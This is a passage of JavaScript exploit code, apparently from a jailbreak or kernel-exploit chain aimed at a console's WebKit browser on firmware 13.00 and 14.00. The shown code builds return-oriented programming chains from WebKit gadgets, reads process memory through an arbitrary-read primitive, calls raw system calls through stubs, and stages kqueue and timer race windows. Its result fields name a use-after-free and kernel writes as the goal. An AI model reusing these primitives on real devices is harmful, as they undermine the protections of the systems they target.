const workerGateCmpRet = guarded(RET_SENTINEL);
const workerEventOk = guarded();
const workerKillRet = guarded(RET_SENTINEL);
const workerPostPollRet = guarded(RET_SENTINEL);
const workerAbort = guarded();
const workerDoneMarker = guarded();
const workerPreKillTsc = guarded();
const workerPostKillTsc = guarded();
const workerPostPollTsc = guarded();
const mainEntered = guarded();
const mainRet = guarded(RET_SENTINEL);
const mainReturnTsc = guarded();
const mainReturned = guarded();
sa.u8.fill(0); oldSa.u8.fill(0); verifySa.u8.fill(0);
maskBefore.u8.fill(0); maskAfter.u8.fill(0); tid.u8.fill(0);
setup.u8.fill(0); changes.u8.fill(0);
workerGateOut.u8.fill(0); workerGateExpected.u8.fill(0);
workerPostOut.u8.fill(0); mainFinalOut.u8.fill(0);
workerTimeout.u8.fill(0); zeroTimeout.u8.fill(0);
settleDelay.u8.fill(0); drainDelay.u8.fill(0);
del.u8.fill(0);
put(sa.dv, 0, T.ret);
sa.dv.setUint32(8, 0, true);
workerTimeout.dv.setUint32(8, 500000000, true);
settleDelay.dv.setUint32(8, 10000000, true);
drainDelay.dv.setUint32(8, 10000000, true);
setKev(setup, 0x00, GATE_ID, EV_ADD | EV_CLEAR,
0, 0, GATE_UDATA);
setKev(setup, 0x20, FILLER_ID, EV_ADD | EV_CLEAR,
0, 0, 0);
setKev(setup, 0x40, FINAL_ID, EV_ADD | EV_CLEAR,
0, 0, FINAL_UDATA);
setKev(changes, 0, GATE_ID, 0, NOTE_TRIGGER, 0,
GATE_UDATA);
for (let i = 1; i + 1 < changeCount; i++) {
setKev(changes, i * 0x20, FILLER_ID,
EV_ADD | EV_CLEAR,
(NOTE_FFCOPY | (i & 0x00ffffff)) >>> 0,
i, 0);
}
setKev(changes, (changeCount - 1) * 0x20, FINAL_ID,
0, NOTE_TRIGGER, 0, FINAL_UDATA);
changes.dv.setUint32(changeCount * 0x20, CANARY0, true);
changes.dv.setUint32(changeCount * 0x20 + 4, CANARY1, true);
changes.dv.setUint32(changeCount * 0x20 + 8,
(CANARY0 ^ 0xffffffff) >>> 0, true);
changes.dv.setUint32(changeCount * 0x20 + 12,
(CANARY1 ^ 0xffffffff) >>> 0, true);
setKev(workerGateExpected, 0, GATE_ID, EV_CLEAR,
0, 0, GATE_UDATA);
const waitCtx = makeCtx("user-order-worker-wait", 0x1000);
const verifyCtx = makeCtx("user-order-worker-verify", 0x1000);
const signalCtx = makeCtx("user-order-worker-signal", 0x1800);
const abortCtx = makeCtx("user-order-worker-abort", 0x400);
const measuredCtx = makeCtx("user-order-main", 0x1000);
if (!waitCtx || !verifyCtx || !signalCtx || !abortCtx
|| !measuredCtx)
return reject("context-allocation");
layout(abortCtx,
terminal(workerAbort.addr, WORKER_ABORT), -1);
const abortStart = ctxStart(abortCtx);
let signalBuild = chain(signalCtx)
.store(workerEventOk.addr, EVENT_OK)
.args([0, 0]).call(T.cpuid)
.rawRepeat(T.ret, 1).call(T.rdtsc)
.saveRax(workerPreKillTsc.addr)
.args([0, SIGWINCH]).call(stubAddr.get(SYS.thr_kill))
.saveRax(workerKillRet.addr)
.args([0, 0]).call(T.cpuid)
.rawRepeat(T.ret, 1).call(T.rdtsc)
.saveRax(workerPostKillTsc.addr)
.args([0, 0, 0, workerPostOut.addr, 1,
zeroTimeout.addr])
.call(stubAddr.get(SYS.kevent))
.saveRax(workerPostPollRet.addr)
.args([0, 0]).call(T.cpuid)
.rawRepeat(T.ret, 1).call(T.rdtsc)
.saveRax(workerPostPollTsc.addr)
.store(workerDoneMarker.addr, WORKER_DONE)
.end();
let signalTidSlot = -1, signalKqSlot = -1;
for (let i = 0; i + 4 < signalBuild.insts.length; i++) {
if (sameI64(signalBuild.insts[i], T.popRdi)
&& signalBuild.insts[i + 1] === 0
&& signalBuild.insts[i + 2] === G.POP_RSI_RET
&& signalBuild.insts[i + 3] === SIGWINCH
&& sameI64(signalBuild.insts[i + 4],
stubAddr.get(SYS.thr_kill)))
signalTidSlot = i + 1;
}
for (let i = 0; i + 6 < signalBuild.insts.length; i++) {
if (sameI64(signalBuild.insts[i], T.popRdi)
&& signalBuild.insts[i + 1] === 0
&& signalBuild.insts[i + 2] === G.POP_RSI_RET
&& signalBuild.insts[i + 3] === 0
&& signalBuild.insts[i + 4] === G.POP_RDX_RET
&& signalBuild.insts[i + 5] === 0)
signalKqSlot = i + 1;
}
if (signalTidSlot < 0 || signalKqSlot < 0)
return reject("signal-context-placeholders");
layout(signalCtx, signalBuild.insts,
signalBuild.targetIdx);
const signalStart = ctxStart(signalCtx);
const verifyPrefix = [
T.popRdi, workerGateOut.addr,
T.popRsi, workerGateExpected.addr,
T.popRdx, 10,
memcmpTarget,
T.popRdi, workerGateCmpRet.addr, T.store
];
const verifySuffix = branchSuffix(0, signalStart,
abortStart);
const verifyInsts = verifyPrefix.concat(verifySuffix.insts);
const verifyPushIndex = verifyPrefix.length
+ verifySuffix.pushOffset;
layout(verifyCtx, verifyInsts, 6);
const verifyStart = ctxStart(verifyCtx);
const waitPrefix = [
T.popRax, STARTED,
T.popRdi, workerStarted.addr, T.store,
T.popRdi, 0, T.popRsi, 0, T.popRdx, 0,
T.popRcx, workerGateOut.addr,
G.POP_R8_RET, 1, G.POP_R9_RET, workerTimeout.addr,
stubAddr.get(SYS.kevent),
T.popRdi, workerGateRet.addr, T.store
];
const waitKqSlot = 6;
const waitSuffix = branchSuffix(-1, verifyStart,
abortStart);
const waitInsts = waitPrefix.concat(waitSuffix.insts);
const waitPushIndex = waitPrefix.length
+ waitSuffix.pushOffset;
let measuredBuild = chain(measuredCtx)
.store(mainEntered.addr, MAIN_ENTERED)
.args([0, changes.addr, changeCount, 0, 0, 0])
.call(stubAddr.get(SYS.kevent))
.saveRax(mainRet.addr)
.args([0, 0]).call(T.cpuid)
.rawRepeat(T.ret, 1).call(T.rdtsc)
.saveRax(mainReturnTsc.addr)
.store(mainReturned.addr, MAIN_RETURNED)
.end();
let measuredKqSlot = -1;
for (let i = 0; i + 2 < measuredBuild.insts.length; i++) {
if (sameI64(measuredBuild.insts[i], T.popRdi)
&& measuredBuild.insts[i + 1] === 0
&& measuredBuild.insts[i + 2] === G.POP_RSI_RET) {
measuredKqSlot = i + 1;
break;
}
}
if (measuredKqSlot < 0)
return reject("main-context-placeholder");
let maskBeforeRc = sc(SYS.sigprocmask, 0, 0,
maskBefore.addr).i32;
const mask0 = maskBefore.dv.getUint32(0, true) >>> 0;
if (maskBeforeRc !== 0 || (mask0 & 0x08000000))
return reject("signal-mask", { rc: maskBeforeRc,
sigwinchBlocked: !!(mask0 & 0x08000000) });
let rc = sc(SYS.thr_self, tid.addr).i32;
const mainTid = tid.dv.getUint32(0, true) >>> 0;
if (rc !== 0 || !mainTid)
return reject("thr-self", { rc: rc, tid: mainTid });
rc = sc(SYS.thr_kill, mainTid, 0).i32;
if (rc !== 0)
return reject("thr-kill-preflight", { rc: rc,
errno: getErrno() });
let kq = -1, installed = false, task = null;
let taskDone = true, setupRc = -2, setupErr = 0;
let workerStartSeen = false, settleRc = -2, settleErr = 0;
let mainErr = 0, mainElapsedMs = 0;
let finalQuery = null;
let finalDelete = null, fillerDelete = null, gateDelete = null;
let closeResult = null, drain = null;
let restoreRc = null, restoreErr = 0, verifySaRc = null;
let maskAfterRc = null, handlerRestored = false;
let maskRestored = false, cleanupComplete = false;
try {
rc = sc(SYS.sigaction, SIGWINCH, sa.addr,
oldSa.addr).i32;
if (rc !== 0) {
result.stage = "sigaction";
result.error = [rc, getErrno()];
} else {
installed = true;
kq = sc(SYS.kqueue).i32;
if (kq < 0) {
result.stage = "kqueue";
result.error = [kq, getErrno()];
} else {
setupRc = sc(SYS.kevent, kq, setup.addr, 3,
0, 0, 0).i32;
setupErr = setupRc < 0 ? getErrno() : 0;
if (setupRc !== 0) {
result.stage = "setup-user-filters";
result.error = [setupRc, setupErr];
} else {
waitInsts[waitKqSlot] = kq;
signalBuild.insts[signalTidSlot] = mainTid;
signalBuild.insts[signalKqSlot] = kq;
measuredBuild.insts[measuredKqSlot] = kq;
layout(signalCtx, signalBuild.insts,
signalBuild.targetIdx);
layout(waitCtx, waitInsts, 17);
layout(measuredCtx, measuredBuild.insts,
measuredBuild.targetIdx);
task = rpc("fire", waitCtx.S.low,
waitCtx.S.hi);
taskDone = false;
const startDeadline = Date.now() + 250;
while (Date.now() < startDeadline) {
if (workerStarted.dv.getUint32(0, true)
=== STARTED) {
workerStartSeen = true; break;
}
}
if (!workerStartSeen) {
result.stage = "worker-start-timeout";
} else {
settleRc = sc(SYS.nanosleep,
settleDelay.addr, 0).i32;
settleErr = settleRc < 0
? getErrno() : 0;
if (settleRc !== 0) {
result.stage
= "worker-preblock-settle";
result.error = [settleRc, settleErr];
} else {
const t0 = Date.now();
fireCtx(measuredCtx,
measuredBuild.insts,
measuredBuild.targetIdx);
mainElapsedMs = Date.now() - t0;
const mr = mainRet.dv.getInt32(
0, true);
mainErr = mr < 0 ? getErrno() : 0;
taskDone = await waitForTask(task,
1000);
if (taskDone) {
const qr = sc(SYS.kevent, kq,
0, 0, mainFinalOut.addr, 1,
zeroTimeout.addr).i32;
finalQuery = [qr, qr < 0
? getErrno() : 0];
} else {
result.stage
= "worker-finish-timeout";
}
}
}
}
}
}
} catch (e) {
result.stage = "exception";
result.error = (e && e.message)
? e.message : String(e);
} finally {
if (task && !taskDone)
taskDone = await waitForTask(task, 750);
if (kq >= 0 && taskDone) {
const deleteOne = function (ident) {
del.u8.fill(0);
setKev(del, 0, ident, EV_DELETE, 0, 0, 0);
const r = sc(SYS.kevent, kq, del.addr, 1,
0, 0, 0).i32;
return [r, r < 0 ? getErrno() : 0];
};
finalDelete = deleteOne(FINAL_ID);
fillerDelete = deleteOne(FILLER_ID);
gateDelete = deleteOne(GATE_ID);
const cr = sc(SYS.close, kq).i32;
closeResult = [cr, cr < 0 ? getErrno() : 0];
kq = -1;
} else if (kq >= 0) {
const cr = sc(SYS.close, kq).i32;
closeResult = [cr, cr < 0 ? getErrno() : 0];
kq = -1;
if (task)
taskDone = await waitForTask(task, 750);
}
if (installed && taskDone) {
const dr = sc(SYS.nanosleep, drainDelay.addr,
0).i32;
drain = [dr, dr < 0 ? getErrno() : 0];
restoreRc = sc(SYS.sigaction, SIGWINCH,
oldSa.addr, 0).i32;
restoreErr = restoreRc < 0 ? getErrno() : 0;
installed = restoreRc !== 0;
verifySaRc = sc(SYS.sigaction, SIGWINCH, 0,
verifySa.addr).i32;
handlerRestored = restoreRc === 0
&& verifySaRc === 0
&& sameBytes(oldSa, verifySa, 0x20);
maskAfterRc = sc(SYS.sigprocmask, 0, 0,
maskAfter.addr).i32;
maskRestored = maskAfterRc === 0
&& sameBytes(maskBefore, maskAfter, 0x10);
}
cleanupComplete = taskDone && kq < 0
&& !!closeResult && closeResult[0] === 0
&& handlerRestored && maskRestored;
}
const gateRc = workerGateRet.dv.getInt32(0, true);
const gateCmpRc = workerGateCmpRet.dv.getInt32(0, true);
const killRc = workerKillRet.dv.getInt32(0, true);
const postPollRc = workerPostPollRet.dv.getInt32(0, true);
const mainRc = mainRet.dv.getInt32(0, true);
const gateFlags
= workerGateOut.dv.getUint16(10, true) >>> 0;
const finalFlags
= mainFinalOut.dv.getUint16(10, true) >>> 0;
const gateEventMatched = gateRc === 1 && gateCmpRc === 0
&& qwordIs(workerGateRet, 1, 0)
&& qwordIs(workerGateCmpRet, 0, 0)
&& workerGateOut.dv.getUint32(0, true) === GATE_ID
&& workerGateOut.dv.getUint32(4, true) === 0
&& workerGateOut.dv.getInt16(8, true) === EVFILT_USER
&& workerGateOut.dv.getUint32(24, true)
=== GATE_UDATA
&& workerGateOut.dv.getUint32(28, true) === 0
&& !(gateFlags & EV_ERROR);
const finalEventMatched = !!finalQuery
&& finalQuery[0] === 1
&& mainFinalOut.dv.getUint32(0, true) === FINAL_ID
&& mainFinalOut.dv.getUint32(4, true) === 0
&& mainFinalOut.dv.getInt16(8, true) === EVFILT_USER
&& mainFinalOut.dv.getUint32(24, true)
=== FINAL_UDATA
&& mainFinalOut.dv.getUint32(28, true) === 0
&& !(finalFlags & EV_ERROR);
const waitStart = ctxStart(waitCtx);
const verifyStartNow = ctxStart(verifyCtx);
const waitDispatch = p.read8(
waitStart.add32(waitPushIndex * 8));
const verifyDispatch = p.read8(
verifyStartNow.add32(verifyPushIndex * 8));
const dispatchOk = gateEventMatched
&& sameI64(waitDispatch, T.popRsp)
&& sameI64(verifyDispatch, T.popRsp);
const preKillTsc = readQword(workerPreKillTsc);
const postKillTsc = readQword(workerPostKillTsc);
const postPollTsc = readQword(workerPostPollTsc);
const returnTsc = readQword(mainReturnTsc);
const tscSupplement = (postKillTsc.lo !== 0
|| postKillTsc.hi !== 0)
&& (postPollTsc.lo !== 0 || postPollTsc.hi !== 0)
&& (returnTsc.lo !== 0 || returnTsc.hi !== 0)
&& u64Cmp(postKillTsc, postPollTsc) <= 0
&& u64Cmp(postPollTsc, returnTsc) <= 0;
const changeCanaryOk
= changes.dv.getUint32(changeCount * 0x20, true)
=== CANARY0
&& changes.dv.getUint32(changeCount * 0x20 + 4, true)
=== CANARY1
&& changes.dv.getUint32(changeCount * 0x20 + 8, true)
=== ((CANARY0 ^ 0xffffffff) >>> 0)
&& changes.dv.getUint32(changeCount * 0x20 + 12, true)
=== ((CANARY1 ^ 0xffffffff) >>> 0);
const guardedBuffers = [workerStarted, workerGateRet,
workerGateCmpRet, workerEventOk, workerKillRet,
workerPostPollRet, workerAbort, workerDoneMarker,
workerPreKillTsc, workerPostKillTsc,
workerPostPollTsc, mainEntered, mainRet,
mainReturnTsc, mainReturned];
let allCanaries = changeCanaryOk;
for (let i = 0; i < guardedBuffers.length; i++)
allCanaries = allCanaries
&& guardOk(guardedBuffers[i]);
const signalBeforeFinal = gateEventMatched && dispatchOk
&& killRc === 0 && postPollRc === 0
&& qwordIs(workerKillRet, 0, 0)
&& qwordIs(workerPostPollRet, 0, 0)
&& workerEventOk.dv.getUint32(0, true) === EVENT_OK
&& workerAbort.dv.getUint32(0, true) === 0
&& workerDoneMarker.dv.getUint32(0, true)
=== WORKER_DONE
&& mainRc === 0 && qwordIs(mainRet, 0, 0)
&& finalEventMatched;
result.worker = {
startedAndSettledBeforeMain: workerStartSeen
&& settleRc === 0,
gateWaitReturn: gateRc,
gateCompareReturn: gateCmpRc,
gateEventMatched: gateEventMatched,
gateOutput: {
ident: workerGateOut.dv.getUint32(0, true) >>> 0,
filter: workerGateOut.dv.getInt16(8, true),
flags: "0x" + gateFlags.toString(16)
},
eventGateEntered:
workerEventOk.dv.getUint32(0, true) === EVENT_OK,
thrKillReturn: killRc,
postKillZeroQueryReturn: postPollRc,
postKillOutput: {
ident: workerPostOut.dv.getUint32(0, true) >>> 0,
filter: workerPostOut.dv.getInt16(8, true),
flags: "0x"
+ workerPostOut.dv.getUint16(10, true)
.toString(16)
},
doneMarker:
workerDoneMarker.dv.getUint32(0, true) === WORKER_DONE,
abortMarker: "0x"
+ workerAbort.dv.getUint32(0, true).toString(16),
taskDone: taskDone,
dispatch: { gateReturn: waitDispatch.toString(),
gateIdentity: verifyDispatch.toString(),
bothContinued: dispatchOk },
tsc: { preKill: preKillTsc, postKill: postKillTsc,
postZeroQuery: postPollTsc }
};
result.main = {
setup: [setupRc, setupErr],
measuredReturn: [mainRc, mainErr],
elapsedMs: mainElapsedMs,
enteredMarker:
mainEntered.dv.getUint32(0, true) === MAIN_ENTERED,
returnedMarker:
mainReturned.dv.getUint32(0, true)
=== MAIN_RETURNED,
postReturnFinalQuery: finalQuery,
finalEventMatched: finalEventMatched,
finalOutput: {
ident: mainFinalOut.dv.getUint32(0, true) >>> 0,
filter: mainFinalOut.dv.getInt16(8, true),
flags: "0x" + finalFlags.toString(16)
},
returnTsc: returnTsc,
changeBufferCanaryIntact: changeCanaryOk
};
result.ordering = {
earlyGateTriggerIndex: 0,
inertFillerTouches: changeCount - 2,
finalTriggerIndex: changeCount - 1,
workerConsumedGate: gateEventMatched,
directedSignalPosted: killRc === 0,
finalAbsentAfterThrKill: postPollRc === 0,
measuredChangelistCompleted: mainRc === 0,
finalPresentAfterMeasuredReturn: finalEventMatched,
signalPostAcceptedBeforeFinalProcessed:
signalBeforeFinal,
signalHandlerDeliveryBeforeFinalObserved: false,
logicalWitness: signalBeforeFinal
? "thr_kill rc0 -> worker zero-query rc0 -> main kevent rc0 -> main FINAL event"
: null,
serializedTscSupplementMatches: tscSupplement
};
result.cleanup = {
workerSettled: taskDone,
deletes: { final: finalDelete,
filler: fillerDelete, gate: gateDelete },
kqueueClose: closeResult,
signalDrain: drain,
sigactionRestore: [restoreRc, restoreErr],
sigactionVerified: handlerRestored,
signalMaskVerifiedUnchanged: maskRestored,
allCanariesIntact: allCanaries,
cleanupDeferred: !cleanupComplete,
handlerRestoreDeferred: installed,
powerCycleRequired: !cleanupComplete,
complete: cleanupComplete
};
result.signalPostAcceptedBeforeFinalProcessed
= signalBeforeFinal;
result.passed = workerStartSeen && settleRc === 0
&& signalBeforeFinal && dispatchOk
&& mainEntered.dv.getUint32(0, true) === MAIN_ENTERED
&& mainReturned.dv.getUint32(0, true) === MAIN_RETURNED
&& !!finalDelete && finalDelete[0] === 0
&& !!fillerDelete && fillerDelete[0] === 0
&& !!gateDelete && gateDelete[0] === 0
&& allCanaries && cleanupComplete;
result.stage = result.passed ? "complete"
: (result.stage || "evidence-mismatch");
return result;
};
let hrtPinnedPhaseActive = false;
let hrtPinnedPhaseUnknown = false;
let hrtVerifiedPhase = null;
let hrtVerifiedA4DispatchGuard = null;
let hrtA4DispatchGuardActive = false;
let hrtA4TransactionActive = false;
const HRT_PHASE_GATE_TTL_MS = 10000;
const HRT_PHASE_REQUIRED_TRIALS = 7;
const HRT_PHASE_DEFAULT_RELEASE_COUNT = 450;
const HRT_PHASE_RELEASE_LOWER_NS = 400000;
const HRT_PHASE_RELEASE_MAX_NS = 300000;
const HRT_PHASE_RELEASE_MAX_SPREAD_NS = 30000;
const HRT_WORKER_DELAY_CALLS = 0;
const HRT_WORKER_RTP = 0x101;
const HRT_WORKER_READY_TIMEOUT_MS = 250;
const HRT_EVF_WAIT_TIMEOUT_US = 100000;
const HRT_EVF_WAIT_FLAGS = 0x12;
const HRT_MEMCMP_SIG = [
0xe5894855, 0xd18948fc, 0x03e9c148, 0x75a748f3,
0xd189480f, 0x07e18348, 0x1175a6f3, 0xc35dc031,
0x000008b9, 0xcf294800, 0xf3ce2948, 0x8ac031a6,
0xd231ff47, 0x29ff568a, 0x90c35dd0, 0x90909090
];
const hrtVerifiedMemcmpTarget = function () {
try {
if (!off.wk___imp_memcmp) return null;
const target = p.read8(
webkitBase.add32(off.wk___imp_memcmp));
for (let i = 0; i < HRT_MEMCMP_SIG.length; i++)
if ((p.read4(target.add32(i * 4)) >>> 0)
!== HRT_MEMCMP_SIG[i])
return null;
return target;
} catch (_) { return null; }
};
const appendHrtNativeScheduleEnter = function (b, currentTid,
targetMask,
workPrio, rc,
checkMask,
checkPrio) {
return b.args([CPU_LEVEL_WHICH, CPU_WHICH_TID, currentTid,
0x10, targetMask.addr])
.call(stubAddr.get(SYS.cpuset_setaffinity))
.saveRax(rc.setAffinity.addr)
.args([RTP_SET, 0, workPrio.addr])
.call(stubAddr.get(SYS.rtprio_thread))
.saveRax(rc.setPriority.addr)
.args([CPU_LEVEL_WHICH, CPU_WHICH_TID, currentTid,
0x10, checkMask.addr])
.call(stubAddr.get(SYS.cpuset_getaffinity))
.saveRax(rc.checkAffinity.addr)
.args([RTP_LOOKUP, 0, checkPrio.addr])
.call(stubAddr.get(SYS.rtprio_thread))
.saveRax(rc.checkPriority.addr);
};
const appendHrtNativeScheduleLeave = function (b, currentTid,
savedMask,
savedPrio, rc,
checkMask,
checkPrio) {
return b.args([CPU_LEVEL_WHICH, CPU_WHICH_TID, currentTid,
0x10, savedMask.addr])
.call(stubAddr.get(SYS.cpuset_setaffinity))
.saveRax(rc.restoreAffinity.addr)
.args([RTP_SET, 0, savedPrio.addr])
.call(stubAddr.get(SYS.rtprio_thread))
.saveRax(rc.restorePriority.addr)
.args([CPU_LEVEL_WHICH, CPU_WHICH_TID, currentTid,
0x10, checkMask.addr])
.call(stubAddr.get(SYS.cpuset_getaffinity))
.saveRax(rc.checkAffinity.addr)
.args([RTP_LOOKUP, 0, checkPrio.addr])
.call(stubAddr.get(SYS.rtprio_thread))
.saveRax(rc.checkPriority.addr);
};
const appendHrtWorkerDelay = function (b, sink) {
for (let i = 0; i < HRT_WORKER_DELAY_CALLS; i++)
b = b.call(stubAddr.get(SYS.getpid))
.saveRax(sink.addr);
return b;
};
const appendHrtWorkerNativePrefix = function (b, currentTid,
targetMask,
workPrio,
enterRc,
checkMask,
checkPrio,
enteredDone,
nativeReady,
waitGate,
sink) {
const timeoutArg = waitGate.timeoutUsec
? waitGate.timeoutUsec.addr : 0;
b = appendHrtNativeScheduleEnter(b, currentTid, targetMask,
workPrio, enterRc, checkMask, checkPrio)
.store(enteredDone.addr, 1)
.store(nativeReady.addr, 1)
.args([waitGate.id, 1, HRT_EVF_WAIT_FLAGS,
waitGate.outPattern.addr,
timeoutArg])
.call(stubAddr.get(SYS.evf_wait))
.saveRax(waitGate.rc.addr);
return appendHrtWorkerDelay(b, sink);
};
const appendHrtMainNativePrefix = function (b, currentTid,
targetMask,
workPrio,
enterRc,
checkMask,
checkPrio,
clockTs,
clockRc) {
return appendHrtNativeScheduleEnter(b, currentTid, targetMask,
workPrio, enterRc, checkMask, checkPrio)
.args([4, clockTs.addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(clockRc.addr);
};
const appendHrtPacingAndRelease = function (b, count, leadCalls,
waitGate, sink) {
const preGoCalls = count - leadCalls;
for (let i = 0; i < preGoCalls; i++)
b = b.call(stubAddr.get(SYS.getpid))
.saveRax(sink.addr);
b = b.args([waitGate.id, 1])
.call(stubAddr.get(SYS.evf_set))
.saveRax(waitGate.setRc.addr);
for (let i = preGoCalls; i < count; i++)
b = b.call(stubAddr.get(SYS.getpid))
.saveRax(sink.addr);
return b;
};
const HRT_A5_CENTER_LAYOUT_VERSION
= "hrt-add-gate-fill-predel-delete-prefix-v2";
const HRT_A5_WAIT_EVIDENCE_VERSION
= "asymmetric-window-edge-fwdeadline-fine-scan-v6";
const HRT_A5_WAIT_GATE_TTL_MS = 10000;
const HRT_A5_TIMING_RVAS = fwk === "14.00" ? {
rdtsc: 0x24f70,
tscFrequency: 0x13e90,
processFrequency: 0x19a0,
processCounter: 0x48d0
} : {
rdtsc: 0x5190,
tscFrequency: 0x0bb0,
processFrequency: 0x162a0,
processCounter: 0x14e30
};
const HRT_A5_SUPPORTED_FW = fwk === "13.00" || fwk === "14.00";
const HRT_A5_NEAR_DEADLINE_TABLE = {
400: { ns: 400000, lo: 0xeb1c432c, hi: 0x001a36e2 },
460: { ns: 460000, lo: 0xf4c6e6d9, hi: 0x001e2584 },
465: { ns: 465000, lo: 0xcaea747d, hi: 0x001e7967 },
470: { ns: 470000, lo: 0xa10e0221, hi: 0x001ecd4a },
475: { ns: 475000, lo: 0x77318fc5, hi: 0x001f212d },
480: { ns: 480000, lo: 0x4d551d68, hi: 0x001f7510 },
482: { ns: 482000, lo: 0x3c968943, hi: 0x001f969e },
483: { ns: 483000, lo: 0x34373f31, hi: 0x001fa765 },
484: { ns: 484000, lo: 0x2bd7f51e, hi: 0x001fb82c },
485: { ns: 485000, lo: 0x2378ab0c, hi: 0x001fc8f3 },
486: { ns: 486000, lo: 0x1b1960fa, hi: 0x001fd9ba },
487: { ns: 487000, lo: 0x12ba16e7, hi: 0x001fea81 },
488: { ns: 488000, lo: 0x0a5accd5, hi: 0x001ffb48 },
490: { ns: 490000, lo: 0xf99c38b0, hi: 0x00201cd5 },
495: { ns: 495000, lo: 0xcfbfc654, hi: 0x002070b8 },
500: { ns: 500000, lo: 0xa5e353f7, hi: 0x0020c49b }
};
let hrtA5NearDeadline = HRT_A5_NEAR_DEADLINE_TABLE[
fwk === "14.00" ? 480 : 400];
let hrtVerifiedA5WaitWindow = null;
let hrtA5WaitWindowActive = false;
let hrtA5PendingSignalWriteAttempted = false;
const hrtA5SelectNearDeadline = function (microseconds) {
microseconds = microseconds | 0;
const selected = HRT_A5_NEAR_DEADLINE_TABLE[microseconds];
const result = { proof: "HRT-A5-DEADLINE-SELECT-SAFE",
firmware: key, requestedUs: microseconds,
selected: false, deadlineNs: null,
requiresFreshC0: true, destructiveWorkAttempted: false,
kernelMemorySafetyRaceAttempted: false };
if (key !== "14.00" && microseconds !== 400) {
result.stage = "fw13-fixed-400us";
return result;
}
if (!selected) {
result.stage = "unsupported-deadline";
result.allowedUs = fwk === "14.00"
? [460,465,470,475,480,482,483,484,485,486,487,
488,490,495,500]
: [400];
return result;
}
if (hrtA5WaitWindowActive || hrtA4TransactionActive
|| hrtPinnedPhaseActive) {
result.stage = "timing-transaction-active";
return result;
}
if (hrtA5PendingSignalWriteAttempted || hrtDeferredState
|| hrtDeferredKqs.length || hrtDeferredFds.length) {
result.stage = "unsafe-prior-state";
return result;
}
hrtVerifiedA5WaitWindow = null;
hrtA5NearDeadline = selected;
result.selected = true;
result.deadlineNs = selected.ns;
result.bintime = { lo: selected.lo, hi: selected.hi };
result.stage = "selected-fresh-c0-required";
return result;
};
const hrtA5WaitWindowProof = async function (count, coreMain,
coreWorker) {
const PROOF = "HRT-A5-WAIT-WINDOW-C0-SAFE";
const CLOCK_MONOTONIC = 4;
const EVFILT_HRT = -15, EVFILT_USER = -11;
const EV_ADD = 0x0001, EV_DELETE = 0x0002;
const EV_DISABLE = 0x0008, EV_ONESHOT = 0x0010;
const EV_CLEAR = 0x0020, EV_ERROR = 0x4000;
const NOTE_FFCOPY = 0xc0000000;
const NOTE_TRIGGER = 0x01000000;
const CURRENT_TID = new int64(0xffffffff, 0xffffffff);
const ENOENT = 2;
const PAIRS = 7;
const SWEEP_DELTA = 64;
const HIT_MIN_NS = 12000;
const MEDIAN_MIN_NS = 20000, MEDIAN_MAX_NS = 120000;
const MEDIAN_AGREEMENT_NS = 5000;
const CENTER_MIN_POSITIVE_PAIRS = PAIRS;
const CONTROL_MAX_POSITIVE_PAIRS = PAIRS - 2;
const CENTER_MAD_MULTIPLIER = 2;
const CENTER_TOTAL_PROMINENCE_NS = MEDIAN_AGREEMENT_NS;
const CENTER_TAIL_PROMINENCE_NS = HIT_MIN_NS;
const WORKER_RTP = 0x101;
const RC_SENTINEL = 0x7f7f7f7f;
const READY = 0x41355244;
const DONE = 0x4135444e;
const ABORT = 0x41354142;
const EVENT_OK = 0x41354556;
const CANARY0 = 0xa5c0f17e, CANARY1 = 0x39d26fa5;
count = count === undefined ? 832 : (count | 0);
coreMain = coreMain === undefined ? 6 : (coreMain | 0);
coreWorker = coreWorker === undefined ? 7 : (coreWorker | 0);
const nearDeadline = hrtA5NearDeadline;
hrtVerifiedA5WaitWindow = null;
const result = {
proof: PROOF, firmware: key, passed: false,
stage: null, error: null,
count: count, coreMain: coreMain,
coreWorker: coreWorker, pairsPerSweepPoint: PAIRS,
nearDeadlineNs: nearDeadline.ns,
pairsRequestedTotal: PAIRS * 3,
layoutVersion: HRT_A5_CENTER_LAYOUT_VERSION,
destructiveWorkAttempted: false,
kernelExploitWorkAttempted: false,
kernelMemorySafetyRaceAttempted: false,
kernelTimingInterleavingMeasured: false,
kernelWriteAttempted: false,
uafAttempted: false, reclaimAttempted: false,
realSignalSent: false, signalNumberUsed: 0,
hrtCreationAttempted: false,
hrtObjectCreatedDuringTest: false,
hrtDeleteUsesNaturalWakeupOnly: true,
livenessBounded: false, detachKernelTimeout: null,
signalMaskMutated: false,
directFlag8Read: false, directSleepPathRead: false,
evidenceNature:
"indirect asymmetric FAR/NEAR wait-window edge",
windowEvidenceVersion: HRT_A5_WAIT_EVIDENCE_VERSION,
countSweepRequiredForEvidence: true,
countSweepPerformed: false, readyForRisk: false,
samples: [], pairs: [], cleanupVerified: false,
cleanupDeferred: false, heldKqs: [],
powerCycleRequired: false
};
const reject = function (stage, detail) {
result.stage = stage;
if (detail !== undefined) result.error = detail;
return result;
};
if (!HRT_A5_SUPPORTED_FW)
return reject("fw13.00-or-fw14.00-only");
if (hrtA5WaitWindowActive || hrtA4TransactionActive
|| hrtPinnedPhaseActive)
return reject("timing-transaction-active");
if (hrtPinnedPhaseUnknown)
return reject("prior-worker-task-unknown");
if (hrtDeferredState || hrtDeferredKqs.length)
return reject("deferred-kqueue-present", {
heldKqs: hrtDeferredKqs.slice(0) });
if (!workerWired || typeof rpc !== "function")
return reject("worker");
if (!G.POP_R8_RET || !G.POP_R9_RET)
return reject("six-argument-gadgets");
if (count - SWEEP_DELTA < 256
|| count + SWEEP_DELTA > 2048)
return reject("count",
"center must be 320..1984 for the +/-64 sweep");
if (coreMain < 0 || coreMain >= 128 || coreWorker < 0
|| coreWorker >= 128 || coreMain === coreWorker)
return reject("cores", "distinct cores in 0..127 required");
const requiredStubs = [SYS.kqueue, SYS.kevent, SYS.close,
SYS.thr_kill, SYS.cpuset_getaffinity,
SYS.cpuset_setaffinity, SYS.rtprio_thread];
for (let i = 0; i < requiredStubs.length; i++)
if (!stubAddr.has(requiredStubs[i]))
return reject("syscall-stub", requiredStubs[i]);
const memcmpTarget = hrtVerifiedMemcmpTarget();
if (!memcmpTarget) return reject("memcmp-signature");
const T = {
popRax: g(off.wk_POP_RAX_RET),
popRcx: g(off.wk_POP_RCX_RET),
popRdx: g(off.wk_POP_RDX_RET),
popRdi: g(off.wk_POP_RDI_RET),
popRsi: g(off.wk_POP_RSI_RET),
popRsp: g(0x6f017),
store: g(off.wk_MOV_QWORD_PTR_RDI_RAX_RET),
